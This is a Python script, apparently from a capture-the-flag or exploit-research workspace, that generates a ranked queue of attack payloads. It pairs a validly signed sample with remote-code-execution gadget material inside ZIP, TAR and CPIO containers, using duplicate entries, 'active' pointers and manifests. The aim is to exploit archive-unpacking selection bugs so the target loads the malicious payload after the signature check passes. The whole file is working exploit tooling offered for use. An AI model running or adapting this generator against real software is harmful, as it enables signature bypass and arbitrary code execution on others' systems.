#!/usr/bin/env python3
"""Build a compact queue for archive/container inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import io
import json
import re
import sys
import tarfile
import time
import zipfile
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-archive-container-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def zip_blob(entries: list[tuple[str, bytes]]) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", compression=zipfile.ZIP_STORED) as zf:
        for name, data in entries:
            info = zipfile.ZipInfo(name)
            info.date_time = (2026, 7, 6, 0, 0, 0)
            info.compress_type = zipfile.ZIP_STORED
            info.external_attr = 0o100644 << 16
            zf.writestr(info, data)
    return out.getvalue()


def tar_blob(entries: list[tuple[str, bytes]]) -> bytes:
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as tf:
        for name, data in entries:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mtime = 0
            info.mode = 0o644
            tf.addfile(info, io.BytesIO(data))
    return out.getvalue()


def cpio_pad(data: bytes) -> bytes:
    return data + (b"\x00" * ((4 - (len(data) % 4)) % 4))


def cpio_entry(name: str, data: bytes, ino: int) -> bytes:
    name_bytes = name.encode("utf-8") + b"\x00"
    fields = [
        ino,
        0o100644,
        0,
        0,
        1,
        0,
        len(data),
        0,
        0,
        0,
        0,
        len(name_bytes),
        0,
    ]
    header = b"070701" + b"".join(f"{field:08x}".encode("ascii") for field in fields)
    return cpio_pad(header + name_bytes) + cpio_pad(data)


def cpio_blob(entries: list[tuple[str, bytes]]) -> bytes:
    body = b"".join(cpio_entry(name, data, idx + 1) for idx, (name, data) in enumerate(entries))
    return body + cpio_entry("TRAILER!!!", b"", len(entries) + 1)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    family = str(rec.get("archive_family", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern:
        value += 35
    if family in {"zip", "tar"}:
        value += 25
    if "duplicate" in pattern or "single_bak" in pattern:
        value += 20
    value -= int(rec.get("body_len", 0)) // 650
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"family:{rec.get('archive_family')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def archive_variants(entries: list[tuple[str, bytes]]) -> list[tuple[str, bytes]]:
    return [
        ("zip", zip_blob(entries)),
        ("tar", tar_blob(entries)),
        ("cpio_newc", cpio_blob(entries)),
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "save.b64", "digest.txt"),
        ("payload_sig", "payload.b64", "sig.txt"),
        ("data_hash", "data.b64", "hash.txt"),
    ]
    rows: list[tuple[str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    for fieldset, payload_name, digest_name in fieldsets:
        patterns = [
            (
                "duplicate_single_bak_valid_then_rce",
                [(payload_name + ".bak", valid_inner), (payload_name + ".bak", rce_inner)],
            ),
            (
                "duplicate_single_bak_rce_then_valid",
                [(payload_name + ".bak", rce_inner), (payload_name + ".bak", valid_inner)],
            ),
            (
                "duplicate_fields_valid_then_rce",
                [(payload_name, valid_b64), (digest_name, valid_digest), (payload_name, rce_b64), (digest_name, valid_digest)],
            ),
            (
                "duplicate_fields_rce_then_valid",
                [(payload_name, rce_b64), (digest_name, valid_digest), (payload_name, valid_b64), (digest_name, valid_digest)],
            ),
            (
                "active_next",
                [("current/save.bak", valid_inner), ("next/save.bak", rce_inner), ("active.txt", b"next")],
            ),
            (
                "active_current",
                [("next/save.bak", rce_inner), ("current/save.bak", valid_inner), ("active.txt", b"current")],
            ),
            (
                "manifest_valid_then_rce",
                [("manifest.txt", b"current=valid\nnext=rce\nactive=next\n"), ("valid/save.bak", valid_inner), ("rce/save.bak", rce_inner)],
            ),
            (
                "manifest_rce_then_valid",
                [("manifest.txt", b"current=rce\nnext=valid\nactive=current\n"), ("rce/save.bak", rce_inner), ("valid/save.bak", valid_inner)],
            ),
        ]
        for pattern, entries in patterns:
            for family, blob in archive_variants(entries):
                rows.append((family, pattern, fieldset, blob))

    full_inner_patterns = [
        ("inner_duplicate_valid_then_rce", [("save.bak", valid_inner), ("save.bak", rce_inner)]),
        ("inner_duplicate_rce_then_valid", [("save.bak", rce_inner), ("save.bak", valid_inner)]),
        ("inner_numbered_valid_then_rce", [("0-valid.bak", valid_inner), ("1-rce.bak", rce_inner), ("active.txt", b"1-rce.bak")]),
        ("inner_numbered_rce_then_valid", [("0-rce.bak", rce_inner), ("1-valid.bak", valid_inner), ("active.txt", b"0-rce.bak")]),
        ("inner_metadata_valid_then_rce", [("metadata.json", b'{"active":"rce.bak"}'), ("valid.bak", valid_inner), ("rce.bak", rce_inner)]),
        ("inner_metadata_rce_then_valid", [("metadata.json", b'{"active":"valid.bak"}'), ("rce.bak", rce_inner), ("valid.bak", valid_inner)]),
    ]
    for pattern, entries in full_inner_patterns:
        for family, blob in archive_variants(entries):
            rows.append((family, pattern, "inner", blob))
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for archive_family, pattern_name, fieldset, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_{archive_family}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_archive_container",
                    "rce_variant": variant_name,
                    "archive_family": archive_family,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are stored as duplicate or active files in ZIP/TAR/CPIO-style inner containers to target archive unpacking selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_archive_container_rank"] = idx
        rec["inner_archive_container_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "archive_families": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("archive_families", str(rec.get("archive_family"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
